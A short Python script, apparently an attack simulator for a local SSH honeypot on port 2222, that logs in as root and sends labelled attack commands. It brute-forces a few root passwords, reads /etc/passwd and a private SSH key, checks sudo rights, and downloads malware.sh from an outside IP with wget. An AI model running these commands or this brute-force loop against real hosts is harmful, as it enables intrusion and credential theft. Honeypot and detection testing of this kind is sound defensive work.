import sys, paramiko

ATTACKS = {
    "recon": ["whoami && uname -a", "ls -la /home"],
    "creds": ["cat /etc/passwd", "cat ~/.ssh/id_rsa"],
    "privesc": ["sudo -l", "chmod +x /tmp/exp.sh"],
    "malware": ["cd /tmp; wget http://203.0.113.44/malware.sh"],
}

tag = sys.argv[1] if len(sys.argv) > 1 else "recon"
c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())

if tag == "bruteforce":
    for p in ["123456", "admin123", "toor"]:
        try: c.connect("127.0.0.1", port=2222, username="root", password=p, timeout=2, look_for_keys=False)
        except Exception: print(f"[bruteforce] tried root:{p}")
        finally: c.close()
else:
    c.connect("127.0.0.1", port=2222, username="root", password="toor", timeout=4, look_for_keys=False)
    for cmd in ATTACKS.get(tag, ATTACKS["recon"]):
        c.exec_command(cmd)
        print(f"[{tag}] sent: {cmd}")
    c.close()
